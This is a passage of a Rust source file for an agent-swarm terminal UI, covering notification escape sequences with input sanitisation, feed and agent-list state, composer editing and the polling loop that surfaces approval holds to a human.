//! Interactive Ratatui TUI for `ekip up` when attached to a real terminal.
//!
//! Layout (responsive 3-column cockpit):
//! - Top vitals strip: swarm name, live/pending/armed/failed/unarmed counts, holds badge, key hints
//! - Left rail (`>= 120` cols; tabbed with Agents on `86..119` cols): Spaces navigation, waiting
//!   Holds (click to inspect), available models, daily budget
//! - Center canvas: active space stream (`#main`, `#work`, `#patches`, `#out`, topic spaces) with
//!   syntax highlighting & shortened hashes, or full-pane Hold inspector (`/hold <id>`), plus
//!   live activity strip and rounded composer
//! - Right rail: `Agents` (Live → Pending → Armed → Failed unarmed → collapsible Unarmed) with resolved `model·effort`,
//!   activity, context, branch, wait conditions, and independent mouse scrolling

mod settings;
mod details;
mod pulse;

use crossterm::event::{self, DisableBracketedPaste, DisableFocusChange, DisableMouseCapture, EnableBracketedPaste, EnableFocusChange, EnableMouseCapture, Event as TermEvent, KeyCode, KeyEvent, KeyModifiers, MouseButton, MouseEvent, MouseEventKind};
use crossterm::execute;
use crossterm::terminal::{disable_raw_mode, enable_raw_mode, EnterAlternateScreen, LeaveAlternateScreen};
use kernel::agent::{How, MentionReach, Sat, Sub};
use kernel::body;
use kernel::holds::{Say, State as HoldState};
use kernel::node::LiveSession;
use kernel::usage::{Basis, DailyUsage};
use kernel::{prompt, Filter, Kernel, Origin, Result, NAME};
use ratatui::backend::CrosstermBackend;
use ratatui::layout::{Constraint, Direction, Layout, Rect};
use ratatui::style::{Color, Modifier, Style};
use ratatui::text::{Line, Span};
use ratatui::widgets::{Block, BorderType, Borders, Gauge, Paragraph, Wrap};
use ratatui::{Frame, Terminal};
use std::collections::{HashMap, HashSet};
use std::io::{self, Write};
use std::path::Path;
use std::time::{Duration, Instant};

/// Minimum gap between desktop notifications of the same urgency so bursts coalesce cleanly.
const NOTIFY_COOLDOWN: Duration = Duration::from_secs(5);

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum NotifyMode {
    /// Notify via terminal OSC/bell when the terminal window is unfocused (default).
    Unfocused,
    /// Notify even while the terminal window is focused.
    Always,
    /// Desktop notifications and terminal bell muted (in-TUI badges still update).
    Off,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum NotifyProtocol {
    /// OSC 777 (`\x1b]777;notify;title;body\x1b\\`): Ghostty, WezTerm, Foot, VTE terminals.
    Osc777,
    /// OSC 9 (`\x1b]9;title: body\x1b\\`): iTerm2, Windows Terminal.
    Osc9,
    /// OSC 99 (`\x1b]99;...\x1b\\`): Kitty.
    Osc99,
    /// BEL (`\x07`): Terminal.app, Alacritty, and any terminal without OSC notify support.
    BellOnly,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum NotifyKind {
    Hold,
    MainReply,
    Alert,
    Test,
}

struct Notifier {
    protocol: NotifyProtocol,
    in_tmux: bool,
    last: Option<(Instant, NotifyKind)>,
}

impl Notifier {
    fn detect() -> Notifier {
        let term_program = std::env::var("TERM_PROGRAM").unwrap_or_default();
        let kitty = std::env::var_os("KITTY_WINDOW_ID").is_some();
        let vte = std::env::var_os("VTE_VERSION").is_some();
        let wt = std::env::var_os("WT_SESSION").is_some();
        let in_tmux = std::env::var_os("TMUX").is_some();
        Notifier { protocol: detect_protocol(&term_program, kitty, vte, wt), in_tmux, last: None }
    }

    fn should_send(&self, mode: NotifyMode, focused: bool, kind: NotifyKind, now: Instant) -> bool {
        if kind == NotifyKind::Test {
            return true;
        }
        let allowed = match mode {
            NotifyMode::Off => false,
            NotifyMode::Unfocused => !focused,
            NotifyMode::Always => true,
        };
        if !allowed {
            return false;
        }
        if let Some((at, prev_kind)) = self.last {
            // A waiting hold bypasses cooldown if the previous notice was not also a hold.
            if now.saturating_duration_since(at) < NOTIFY_COOLDOWN && !(kind == NotifyKind::Hold && prev_kind != NotifyKind::Hold) {
                return false;
            }
        }
        true
    }

    fn send(&mut self, mode: NotifyMode, focused: bool, kind: NotifyKind, title: &str, body: &str) {
        let now = Instant::now();
        if !self.should_send(mode, focused, kind, now) {
            return;
        }
        let seq = format_notification(self.protocol, self.in_tmux, title, body);
        let mut out = io::stdout();
        let _ = out.write_all(seq.as_bytes());
        let _ = out.flush();
        self.last = Some((now, kind));
    }
}

fn detect_protocol(term_program: &str, has_kitty: bool, has_vte: bool, has_wt: bool) -> NotifyProtocol {
    if has_kitty {
        return NotifyProtocol::Osc99;
    }
    match term_program.to_ascii_lowercase().as_str() {
        "ghostty" | "wezterm" | "foot" => NotifyProtocol::Osc777,
        "iterm.app" => NotifyProtocol::Osc9,
        _ if has_vte => NotifyProtocol::Osc777,
        _ if has_wt => NotifyProtocol::Osc9,
        _ => NotifyProtocol::BellOnly,
    }
}

/// Strip every control character (including ESC/BEL/ST) and OSC field separators, collapse
/// whitespace, and cap length so no text can break out of an OSC sequence.
fn sanitize_notify(text: &str, max_chars: usize) -> String {
    let mut out = String::new();
    let mut prev_space = true;
    let mut count = 0usize;
    for c in text.chars() {
        if c.is_control() {
            if matches!(c, '\n' | '\r' | '\t') && !prev_space && count < max_chars {
                out.push(' ');
                count += 1;
                prev_space = true;
            }
            continue;
        }
        let mapped = if c == ';' { ',' } else { c };
        if mapped.is_whitespace() {
            if !prev_space && count < max_chars {
                out.push(' ');
                count += 1;
                prev_space = true;
            }
            continue;
        }
        if count >= max_chars {
            break;
        }
        out.push(mapped);
        count += 1;
        prev_space = false;
    }
    out.trim_end().to_string()
}

fn wrap_tmux_passthrough(osc: &str) -> String {
    let mut out = String::with_capacity(osc.len() + 16);
    out.push_str("\x1bPtmux;");
    for ch in osc.chars() {
        if ch == '\x1b' {
            out.push_str("\x1b\x1b");
        } else {
            out.push(ch);
        }
    }
    out.push_str("\x1b\\");
    out
}

fn format_notification(protocol: NotifyProtocol, in_tmux: bool, title: &str, body: &str) -> String {
    let title = sanitize_notify(title, 64);
    let body = sanitize_notify(body, 120);
    let osc = match protocol {
        NotifyProtocol::BellOnly => return "\x07".to_string(),
        NotifyProtocol::Osc777 => format!("\x1b]777;notify;{title};{body}\x1b\\"),
        NotifyProtocol::Osc9 => format!("\x1b]9;{title}: {body}\x1b\\"),
        NotifyProtocol::Osc99 => format!("\x1b]99;i=1:d=0:p=title;{title}\x1b\\\x1b]99;i=1:d=1:p=body;{body}\x1b\\"),
    };
    if in_tmux {
        // Inside tmux, also emit BEL so tmux's own bell monitor triggers even when
        // `allow-passthrough` is disabled.
        format!("\x07{}", wrap_tmux_passthrough(&osc))
    } else {
        osc
    }
}

/// The most rows the composer grows to before it scrolls.
const COMPOSER_MAX_ROWS: usize = 8;

/// T2: how much of what a body wrote the feed quotes under a node's line.
const QUOTED_LINES: usize = 8;

const SPINNER: [&str; 10] = ["⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"];

#[derive(Clone, Copy, PartialEq, Eq)]
enum CompactTab {
    Agents,
    Nav,
}

#[derive(Clone, Debug, PartialEq, Eq)]
enum FeedKind {
    Person,
    Agent,
    Milestone,
    Hold,
    System,
    /// T2: the node speaking: an alert or not, by the kind of its note.
    Node { alert: bool },
}

/// One `@<id>` mention on an event, established by `Kernel::mention_reach`: the T3-safe name of
/// the mentioned identity, the wake word (`yes`, `no`, `not yet`, `counts`, `person`, `unknown`),
/// and a short qualifier when established (`running`, `pending`, `unarmed`, `armed elsewhere`,
/// `cannot read`, `undone`, `self`, `count met`). Mentions whose target has already woken past
/// the event (`passed`) are omitted so historical cards stay quiet.
#[derive(Clone, Debug, PartialEq, Eq)]
struct MentionNote {
    name: String,
    wake: &'static str,
    detail: Option<&'static str>,
}

impl MentionNote {
    fn from_reach(who: &Who, reach: &MentionReach) -> Option<Self> {
        if reach.wake == "passed" {
            return None;
        }
        Some(Self { name: who.name(&reach.to), wake: reach.wake, detail: reach.detail })
    }

    fn label(&self) -> String {
        if self.wake == "person" {
            return "person".to_string();
        }
        if self.wake == "unknown" {
            return match self.detail {
                Some(d) => format!("unknown ({d})"),
                None => "unknown".to_string(),
            };
        }
        match self.detail {
            Some(d) => format!("wake {} ({d})", self.wake),
            None => format!("wake {}", self.wake),
        }
    }
}

#[derive(Clone)]
struct FeedItem {
    kind: FeedKind,
    author: String,
    meta: String,
    body: String,
    /// T2: text a body or a check wrote, drawn quoted under the node's line, in a style of its own.
    quoted: Option<String>,
    /// T3: the author is the orchestrator itself, by its key, not by a label.
    orchestrator: bool,
    /// When it happened, in milliseconds since the epoch: drawn as the local time beside it.
    at: Option<u64>,
    /// Tagged recipients stay on the message even after a wake has passed it.
    recipients: Vec<String>,
    /// Mention wake statuses established by `Kernel::mention_reach`, omitted once `passed`.
    mentions: Vec<MentionNote>,
    /// Kept while any mention on a `#main` feed item can still change (e.g. until the target wakes
    /// past it or receives a grant), so polling refreshes it live without re-querying old events.
    mention_event: Option<kernel::Event>,
}

/// T2: a node's note as a line of the feed. `agent` is the name the terminal UI gives the agent
/// the note is about.
fn feed_of_note(note: &NodeNote, agent: Option<&str>) -> FeedItem {
    let body = match agent {
        Some(name) => format!("{name} {}", note.said),
        None => note.said.clone(),
    };
    FeedItem {
        kind: FeedKind::Node { alert: note.alert },
        author: "node".to_string(),
        meta: String::new(),
        body: prompt::for_terminal(&body),
        quoted: note.quoted.as_deref().map(prompt::for_terminal),
        orchestrator: false,
        at: None,
        recipients: Vec::new(),
        mentions: Vec::new(),
        mention_event: None,
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum AgentState {
    Running,
    /// Spawned, has not opened a first session yet (queued or held back).
    Pending,
    /// Not running, has at least one live subscription.
    Armed,
    /// Ran at least once, not running, has no live subscription.
    Unarmed,
}

#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
struct AgentTokens {
    /// Reported tokens from closed sessions, counted on the node's budget basis.
    reported: u64,
    /// Context-size estimates from closed sessions that reported no final token count.
    estimated: u64,
    /// Closed sessions whose harness reported neither final tokens nor context size.
    unreported: usize,
}

#[derive(Clone)]
struct ThreadRow {
    label: String,
    /// The agent's key, and the key of whoever spawned it when that is an agent.
    key: String,
    parent: Option<String>,
    body: String,
    model: Option<String>,
    effort: Option<String>,
    role: Option<&'static str>,
    state: AgentState,
    elapsed_s: u64,
    tool_calls: u64,
    last_tool: Option<String>,
    sessions: usize,
    tokens: u64,
    /// Context-size estimates from closed sessions that reported no final token count.
    estimated: u64,
    /// Provisional budget-basis estimate for the agent's currently open session, if any.
    live_estimate: u64,
    /// Closed sessions whose harness reported no count: the budget charges a flat stand-in for
    /// each, the display shows none and says how many.
    unreported: usize,
    last_failed: Option<&'static str>,
    waits: Vec<String>,
}

impl ThreadRow {
    fn is_running(&self) -> bool {
        self.state == AgentState::Running
    }

    /// Collapsed by default under `Unarmed`: only agents that ran, ended cleanly, and armed nothing.
    /// Pending agents and failed/capped/lost unarmed agents stay visible so nothing is hidden as "Done".
    fn collapsed(&self) -> bool {
        self.state == AgentState::Unarmed && self.last_failed.is_none()
    }
}

#[derive(Clone)]
struct HoldRow {
    hold: String,
    kind: String,
    by: String,
    tainted: bool,
    shown: String,
    /// T1: the body and every item it refers to (what it sends) are given whole.
    all_whole: bool,
    summary: String,
    /// T1: all of it, as the hold pane draws it: the body and each item it refers to.
    full: String,
}

/// T1: a hold drawn whole in the main pane, and which of its rows have been on screen.
struct Pane {
    hold: String,
    top: usize,
    width: usize,
    rows: Vec<String>,
    drawn: Vec<bool>,
}

#[derive(Clone)]
struct SpaceRow {
    /// The space's id, for Pulse's reads; empty in tests that need none.
    id: String,
    name: String,
    badge: String,
    count: usize,
}

struct Snapshot {
    trees: HashMap<String, kernel::worktree::Record>,
    folder_name: String,
    live: Vec<LiveSession>,
    /// T3: each live session's agent, named as the feed names it.
    live_names: Vec<String>,
    threads: Vec<ThreadRow>,
    holds: Vec<HoldRow>,
    spaces: Vec<SpaceRow>,
    bodies: Vec<String>,
    budget_basis: kernel::usage::Basis,
    tokens_used: u64,
    tokens_budget: Option<u64>,
    /// Pulse: open sessions and those closed inside its horizon, already reduced to what the
    /// charts need. Usage is the close record's, never an estimate.
    pulse_sessions: Vec<pulse::model::SessionMark>,
    /// Pulse: context used and window at each agent's last close that reported both.
    last_ctx: HashMap<String, (u64, u64)>,
    /// 0.2.1: repeating subscriptions ("what each standing agent owes"), sampled at `schedules_at_ms`.
    schedules: Vec<kernel::agent::Schedule>,
    schedules_at_ms: u64,
}

impl Snapshot {
    /// Nothing at all: for drawing Pulse's surfaces that need no agents.
    fn empty_for_pulse() -> Snapshot {
        Snapshot {
            trees: HashMap::new(),
            folder_name: String::new(),
            live: Vec::new(),
            live_names: Vec::new(),
            threads: Vec::new(),
            holds: Vec::new(),
            spaces: Vec::new(),
            bodies: Vec::new(),
            budget_basis: Basis::default(),
            tokens_used: 0,
            tokens_budget: None,
            pulse_sessions: Vec::new(),
            last_ctx: HashMap::new(),
            schedules: Vec::new(),
            schedules_at_ms: 0,
        }
    }
}

#[derive(Default)]
struct HitTargets {
    close_details: Option<Rect>,
    agents_tab: Option<Rect>,
    nav_tab: Option<Rect>,
    agents_area: Option<Rect>,
    done_toggle: Option<Rect>,
    hold_approve: Option<(Rect, String)>,
    hold_reject: Option<(Rect, String)>,
    hold_close: Option<Rect>,
    hold_rows: Vec<(Rect, String)>,
    space_rows: Vec<(Rect, String)>,
    top_spaces: Vec<(Rect, String)>,
}

struct App {
    /// Name of the space currently displayed in the center pane (default `"main"`).
    active_space: String,
    /// Live merged stream for `#main` (messages + milestones + node notes).
    main_feed: Vec<FeedItem>,
    /// Loaded events when viewing any non-`main` space (`#work`, `#patches`, `#out`, etc.).
    space_feed: Vec<FeedItem>,
    input: String,
    cursor_char: usize,
    /// The width the composer last wrapped its text to, so Up and Down move by the rows on
    /// screen. Zero until the first draw: no wrapping.
    composer_w: usize,
    history: Vec<String>,
    history_idx: Option<usize>,
    scroll_up: usize,
    agents_scroll: usize,
    show_done: bool,
    /// The agents pane shows who spawned whom, as a tree, instead of the flat list.
    show_tree: bool,
    hide_tools: bool,
    panel: Option<details::Panel>,
    tab: CompactTab,
    tick: usize,
    status_flash: Option<(String, Instant)>,
    pending_settings: HashMap<String, String>,
    snap: Snapshot,
    hits: HitTargets,
    /// T1: the hold drawn whole in the main pane, if one is.
    pane: Option<Pane>,
    /// T1: holds whose every row the terminal drew: only these take a yes from here.
    read: HashSet<String>,
    /// Whether the terminal window currently has focus (updated via `EnableFocusChange`).
    focused: bool,
    /// When to emit terminal-native notifications (OSC 9/777/99 or BEL).
    notify_mode: NotifyMode,
    /// New replies or blocking alerts in `#main` while unfocused or viewing another space.
    unread_main: usize,
    /// Pulse: the full-screen view Ctrl+L enters. The chat's draft, cursor, space and scroll
    /// are left as they were while it is open.
    pulse: pulse::PulseView,
}

impl App {
    /// Scroll the main pane: `up` rows towards the start, or towards the end when negative.
    fn scroll(&mut self, up: isize) {
        match &mut self.pane {
            Some(p) => p.top = p.top.saturating_add_signed(-up),
            None => self.scroll_up = self.scroll_up.saturating_add_signed(up),
        }
    }
    fn flash(&mut self, msg: impl Into<String>) {
        self.status_flash = Some((msg.into(), Instant::now()));
    }
    fn mark_main_unread(&mut self) {
        if self.panel.is_some() || self.pulse.open || !self.focused || self.active_space != prompt::FIRST_SPACE {
            self.unread_main = self.unread_main.saturating_add(1);
        }
    }
    fn clear_unread_if_viewing_main(&mut self) {
        if self.panel.is_none() && !self.pulse.open && self.focused && self.active_space == prompt::FIRST_SPACE {
            self.unread_main = 0;
        }
    }
    fn push_main(&mut self, item: FeedItem) {
        self.main_feed.push(item);
        if self.main_feed.len() > 400 {
            let over = self.main_feed.len() - 400;
            self.main_feed.drain(..over);
        }
    }
    fn current_feed(&self) -> &[FeedItem] {
        if self.active_space == prompt::FIRST_SPACE {
            &self.main_feed
        } else {
            &self.space_feed
        }
    }
    fn insert_char(&mut self, c: char) {
        let byte_idx = char_to_byte(&self.input, self.cursor_char);
        self.input.insert(byte_idx, c);
        self.cursor_char += 1;
    }
    fn backspace(&mut self) {
        if self.cursor_char == 0 {
            return;
        }
        let start = char_to_byte(&self.input, self.cursor_char - 1);
        let end = char_to_byte(&self.input, self.cursor_char);
        self.input.replace_range(start..end, "");
        self.cursor_char -= 1;
    }
    fn delete(&mut self) {
        let len = self.input.chars().count();
        if self.cursor_char >= len {
            return;
        }
        let start = char_to_byte(&self.input, self.cursor_char);
        let end = char_to_byte(&self.input, self.cursor_char + 1);
        self.input.replace_range(start..end, "");
    }
    /// A paste: all of it at the cursor as one edit, its line breaks kept. It never sends.
    fn paste(&mut self, text: &str) {
        let clean = clean_paste(text);
        let byte_idx = char_to_byte(&self.input, self.cursor_char);
        self.input.insert_str(byte_idx, &clean);
        self.cursor_char += clean.chars().count();
    }
    /// Home and End: the start or the end of the line the cursor is on, between line breaks.
    fn line_home(&mut self) {
        let chars: Vec<char> = self.input.chars().collect();
        let at = self.cursor_char.min(chars.len());
        self.cursor_char = chars[..at].iter().rposition(|&c| c == '\n').map_or(0, |i| i + 1);
    }
    fn line_end(&mut self) {
        let chars: Vec<char> = self.input.chars().collect();
        let at = self.cursor_char.min(chars.len());
        self.cursor_char = chars[at..].iter().position(|&c| c == '\n').map_or(chars.len(), |i| at + i);
    }
    /// Up (`-1`) or Down (`1`) one row of the composer as it is wrapped on screen, keeping the
    /// column. False when there is no row that way: the caller then walks the history.
    fn move_row(&mut self, delta: isize) -> bool {
        let rows = composer_rows(&self.input, self.composer_w);
        let (row, col) = composer_cursor(&self.input, &rows, self.cursor_char);
        let Some(target) = row.checked_add_signed(delta).filter(|t| *t < rows.len()) else { return false };
        self.cursor_char = index_at_col(&self.input, &rows, target, col);
        true
    }
}

fn char_to_byte(s: &str, idx: usize) -> usize {
    s.char_indices().nth(idx).map(|(b, _)| b).unwrap_or(s.len())
}

/// The columns a character takes in the terminal: two for a wide one, as ratatui measures it.
fn char_width(c: char) -> usize {
    let mut buf = [0u8; 4];
    Span::raw(&*c.encode_utf8(&mut buf)).width()
}

/// Pasted text as the composer keeps it: `\r\n` and `\r` become `\n`, a tab four spaces, and
/// every other control character is dropped.
fn clean_paste(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '\r' => {
                if chars.peek() == Some(&'\n') {
                    chars.next();
                }
                out.push('\n');
            }
            '\n' => out.push('\n'),
            '\t' => out.push_str("    "),
            c if c.is_control() => {}
            c => out.push(c),
        }
    }
    out
}

/// One row of the composer on screen: the characters `start..end` of the input (by char index),
/// and whether a line break, or the end of the input, closes it rather than the box's edge.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
struct ComposerRow {
    start: usize,
    end: usize,
    hard: bool,
}

/// The input as rows of at most `width` columns: a line break starts a new row, and so does a
/// character that would pass the edge. A `width` of zero wraps nothing.
fn composer_rows(text: &str, width: usize) -> Vec<ComposerRow> {
    let width = if width == 0 { usize::MAX } else { width };
    let mut rows = Vec::new();
    let (mut start, mut used) = (0usize, 0usize);
    for (i, c) in text.chars().enumerate() {
        if c == '\n' {
            rows.push(ComposerRow { start, end: i, hard: true });
            start = i + 1;
            used = 0;
            continue;
        }
        let w = char_width(c);
        if used + w > width && i > start {
            rows.push(ComposerRow { start, end: i, hard: false });
            start = i;
            used = 0;
        }
        used += w;
    }
    rows.push(ComposerRow { start, end: text.chars().count(), hard: true });
    rows
}

/// The row and the column (in terminal columns) the cursor is drawn at. At the edge where a row
/// wraps, the cursor sits at the start of the next row.
fn composer_cursor(text: &str, rows: &[ComposerRow], cursor: usize) -> (usize, usize) {
    let row = rows.iter().rposition(|r| r.start <= cursor).unwrap_or(0);
    let r = rows[row];
    let col = text.chars().skip(r.start).take(cursor.min(r.end).saturating_sub(r.start)).map(char_width).sum();
    (row, col)
}

/// The char index in row `row` nearest to column `col` without passing it. A row that wraps at
/// the edge never takes its last position, which is drawn as the next row's start.
fn index_at_col(text: &str, rows: &[ComposerRow], row: usize, col: usize) -> usize {
    let r = rows[row];
    let last = if r.hard || r.end == r.start { r.end } else { r.end - 1 };
    let mut used = 0;
    let mut idx = r.start;
    for c in text.chars().skip(r.start).take(last - r.start) {
        let w = char_width(c);
        if used + w > col {
            break;
        }
        used += w;
        idx += 1;
    }
    idx
}

struct TerminalGuard;
impl Drop for TerminalGuard {
    fn drop(&mut self) {
        let _ = disable_raw_mode();
        let _ = execute!(io::stdout(), DisableFocusChange, DisableBracketedPaste, DisableMouseCapture, LeaveAlternateScreen);
    }
}

/// Run the interactive TUI attached to `folder` until the user presses Ctrl-C / Esc or `/quit`.
pub fn run(folder: &Path, person: Option<&str>, server_url: &str, notes: std::sync::mpsc::Receiver<NodeNote>, timer_floor_ms: u64, budget_basis: kernel::usage::Basis) -> Result<()> {
    let mut k = Kernel::open(folder)?;
    k.budget_basis = budget_basis;
    let me_key = person.and_then(|p| k.store.load_key(p).ok()).map(|id| id.id());
    let reader = match person {
        Some(p) => k.session_as(p)?,
        None => k.session(k.store.node_key()?),
    };

    let main_id = k.space_id(prompt::FIRST_SPACE)?;
    let main_filter = Filter { spaces: vec![main_id.clone()], ..Filter::default() };

    // Load recent `main` messages so returning to an existing swarm shows context immediately
    let (initial_main, mut main_cursor) = reader.query(&main_filter, &kernel::Cursor::default(), 200)?;
    let who_init = Who::of(&k, me_key.as_deref());
    let mut initial_feed = Vec::new();
    let skip = initial_main.len().saturating_sub(40);
    for f in initial_main.into_iter().skip(skip) {
        let is_me = me_key.as_deref() == Some(f.event.by.as_str());
        let author = who_init.as_ref().map_or_else(|| f.event.by.chars().take(8).collect(), |w| w.name(&f.event.by));
        let body = match &f.event.body {
            kernel::Body::Text(t) => prompt::for_terminal(t),
            kernel::Body::Blob(_) => format!("(file: `{NAME} fetch {}`)", f.event.id),
        };
        let at = f.event.at.0;
        let is_orch = who_init.as_ref().is_some_and(|w| w.is_orchestrator(&f.event.by));
        let recipients = who_init.as_ref().map(|w| recipients(w, &f.event)).unwrap_or_default();
        let mentions = who_init.as_ref().map(|w| event_mentions(&k, w, &f.event)).unwrap_or_default();
        let mention_event = mentions_can_change(&mentions).then_some(f.event);
        initial_feed.push(FeedItem {
            kind: if is_me { FeedKind::Person } else { FeedKind::Agent },
            author,
            meta: stamp_of(f.origin, f.tainted),
            body,
            quoted: None,
            orchestrator: is_orch,
            at: Some(at),
            recipients,
            mentions,
            mention_event,
        });
    }
    if initial_feed.is_empty() {
        initial_feed.push(FeedItem {
            kind: FeedKind::System,
            author: NAME.to_string(),
            meta: String::new(),
            body: format!("Connected · {server_url}"),
            quoted: None,
            orchestrator: false,
            at: Some(kernel::kernel::wall_clock()),
            recipients: Vec::new(),
            mentions: Vec::new(),
            mention_event: None,
        });
    }

    // Track `work` and `patches` from now for compact milestones in `#main`
    let mut side_cursors: Vec<(String, Filter, kernel::Cursor)> = Vec::new();
    for sname in ["work", "patches"] {
        if let Ok(sid) = k.space_id(sname) {
            let f = Filter { spaces: vec![sid], ..Filter::default() };
            if let Ok((_, cur)) = reader.query(&f, &kernel::Cursor::default(), 1_000_000) {
                side_cursors.push((sname.to_string(), f, cur));
            }
        }
    }

    let mut seen_holds: HashSet<String> = HashSet::new();

    let folder_name = folder.canonicalize().ok().and_then(|p| p.file_name().map(|n| n.to_string_lossy().into_owned())).unwrap_or_else(|| "swarm".to_string());
    let Some(who_now) = Who::of(&k, me_key.as_deref()) else { return Err(kernel::Error::Bad("the swarm's names cannot be read".into())) };
    let snap = build_snapshot(&k, &reader, &folder_name, &who_now, timer_floor_ms)?;

    let mut app = App {
        active_space: prompt::FIRST_SPACE.to_string(),
        main_feed: initial_feed,
        space_feed: Vec::new(),
        input: String::new(),
        cursor_char: 0,
        composer_w: 0,
        history: Vec::new(),
        history_idx: None,
        scroll_up: 0,
        agents_scroll: 0,
        show_done: false,
        show_tree: false,
        hide_tools: true,
        panel: None,
        tab: CompactTab::Agents,
        tick: 0,
        status_flash: None,
        pending_settings: HashMap::new(),
        snap,
        hits: HitTargets::default(),
        pane: None,
        read: HashSet::new(),
        focused: true,
        notify_mode: NotifyMode::Unfocused,
        unread_main: 0, pulse: Default::default(),
    };
    let mut notifier = Notifier::detect();
    let notify_title = format!("{NAME} · {folder_name}");
    let mut first_poll = true;

    enable_raw_mode()?;
    let mut stdout = io::stdout();
    let _guard = TerminalGuard;
    execute!(stdout, EnterAlternateScreen, EnableMouseCapture, EnableBracketedPaste, EnableFocusChange)?;
    let backend = CrosstermBackend::new(stdout);
    let mut terminal = Terminal::new(backend)?;
    terminal.clear()?;

    let mut last_poll = Instant::now() - Duration::from_secs(1);

    loop {
        if last_poll.elapsed() >= Duration::from_millis(250) {
            last_poll = Instant::now();
            app.tick = app.tick.wrapping_add(1);
            if let Some((_, at)) = &app.status_flash {
                if at.elapsed() >= Duration::from_secs(4) {
                    app.status_flash = None;
                }
            }

            // T2: the node's own line, alert or not by the kind of the note; what a body or a
            // check wrote is quoted under it, never drawn as the node's or as a hold
            while let Ok(note) = notes.try_recv() {
                let who = Who::of(&k, me_key.as_deref());
                let agent = note.agent.as_deref().map(|a| who.as_ref().map_or_else(|| a.chars().take(8).collect(), |w| w.name(a)));
                if note.notify {
                    app.mark_main_unread();
                    let summary = match agent.as_deref() {
                        Some(who_name) => format!("{who_name}: {}", note.said),
                        None => note.said.clone(),
                    };
                    notifier.send(app.notify_mode, app.focused, NotifyKind::Alert, &notify_title, &summary);
                }
                // the note carries no time of its own: it is drawn at the time it arrived
                let mut item = feed_of_note(&note, agent.as_deref());
                item.at = Some(kernel::kernel::wall_clock());
                app.push_main(item);
            }

            if let Some(who) = Who::of(&k, me_key.as_deref()) {
                if let Some(panel) = &mut app.panel {
                    panel.poll(&reader, &who);
                }
                // 1. New `main` messages
                if let Ok((found, next)) = reader.query(&main_filter, &main_cursor, 200) {
                    main_cursor = next;
                    for f in found {
                        if me_key.as_deref() == Some(f.event.by.as_str()) {
                            continue;
                        }
                        let author = who.name(&f.event.by);
                        let is_orch = who.is_orchestrator(&f.event.by);
                        let body = match &f.event.body {
                            kernel::Body::Text(t) => prompt::for_terminal(t),
                            kernel::Body::Blob(_) => format!("(file: `{NAME} fetch {}`)", f.event.id),
                        };
                        app.mark_main_unread();
                        // Kernel-authored summary only: never echo untrusted agent text into OSC.
                        let who_short = if is_orch { "orchestrator" } else { author.as_str() };
                        notifier.send(app.notify_mode, app.focused, NotifyKind::MainReply, &notify_title, &format!("{who_short} replied in #{}", prompt::FIRST_SPACE));
                        let at = f.event.at.0;
                        let recipients = recipients(&who, &f.event);
                        let mentions = event_mentions(&k, &who, &f.event);
                        let mention_event = mentions_can_change(&mentions).then_some(f.event);
                        app.push_main(FeedItem {
                            kind: FeedKind::Agent,
                            author,
                            meta: stamp_of(f.origin, f.tainted),
                            body,
                            quoted: None,
                            orchestrator: is_orch,
                            at: Some(at),
                            recipients,
                            mentions,
                            mention_event,
                        });
                    }
                }

                // 2. Compact milestones from `work` and `patches` into `#main`
                for (label, filter, scursor) in &mut side_cursors {
                    if let Ok((events, next)) = reader.query(filter, scursor, 200) {
                        *scursor = next;
                        for f in events {
                            if me_key.as_deref() == Some(f.event.by.as_str()) {
                                continue;
                            }
                            let writer = who.name(&f.event.by);
                            let summary = match &f.event.body {
                                kernel::Body::Blob(_) => format!("submitted file (event {})", &f.event.id[..8]),
                                kernel::Body::Text(t) => {
                                    let clean = prompt::for_terminal(t);
                                    let first = clean.lines().find(|l| !l.trim().is_empty()).unwrap_or("").trim();
                                    let clipped: String = first.chars().take(120).collect();
                                    if first.chars().count() > 120 { format!("{clipped}...") } else { clipped }
                                }
                            };
                            let at = f.event.at.0;
                            let recipients = recipients(&who, &f.event);
                            let mentions = event_mentions(&k, &who, &f.event);
                            let mention_event = mentions_can_change(&mentions).then_some(f.event);
                            app.push_main(FeedItem {
                                kind: FeedKind::Milestone,
                                author: format!("[{label}] {writer}"),
                                meta: stamp_of(f.origin, f.tainted),
                                body: summary,
                                quoted: None,
                                orchestrator: false,
                                at: Some(at),
                                recipients,
                                mentions,
                                mention_event,
                            });
                        }
                    }
                }

                // 3. Session alerts arrive as typed node notes. Normal exits only
                // update the agent list and budget when the snapshot refreshes.
                if let Ok(new_snap) = build_snapshot(&k, &reader, &folder_name, &who, timer_floor_ms) {
                    for h in &new_snap.holds {
                        if seen_holds.insert(h.hold.clone()) {
                            let taint = if h.tainted { " [tainted]" } else { "" };
                            let id = &h.hold[..8];
                            if !first_poll {
                                notifier.send(app.notify_mode, app.focused, NotifyKind::Hold, &notify_title, &format!("Hold waiting: {} from {}{taint}", h.kind, h.by));
                            }
                            app.push_main(FeedItem {
                                kind: FeedKind::Hold,
                                author: format!("HOLD {id} {}{taint}", h.kind),
                                meta: String::new(),
                                body: format!("by {} — {} — /hold {id} to read all of it, then /approve {id} or /reject {id}", h.by, h.summary),
                                quoted: None,
                                orchestrator: false,
                                at: Some(kernel::kernel::wall_clock()),
                                recipients: Vec::new(),
                                mentions: Vec::new(),
                                mention_event: None,
                            });
                        }
                    }
                    app.snap = new_snap;
                }
                // Only live samples while closed. History is demand-driven.
                app.pulse.poll(&reader, &app.snap, kernel::kernel::wall_clock());

                // Refresh live mention wake markers on `#main` items until their targets wake past them.
                refresh_main_mentions(&k, &who, &mut app.main_feed);

                // 4. If viewing another space (`#work`, `#patches`, `#out`, etc.), refresh its feed
                if app.active_space != prompt::FIRST_SPACE {
                    app.space_feed = load_space_feed(&k, &reader, &who, &app.active_space);
                }
            }
            if !app.pending_settings.is_empty() {
                if let Ok(cards) = k.cards(kernel::kernel::wall_clock()) {
                    settings::check(&mut app, &cards);
                }
            }
            first_poll = false;
        }

        terminal.draw(|f| draw(f, &mut app))?;

        if event::poll(Duration::from_millis(60))? {
            match event::read()? {
                TermEvent::FocusLost => {
                    app.focused = false;
                }
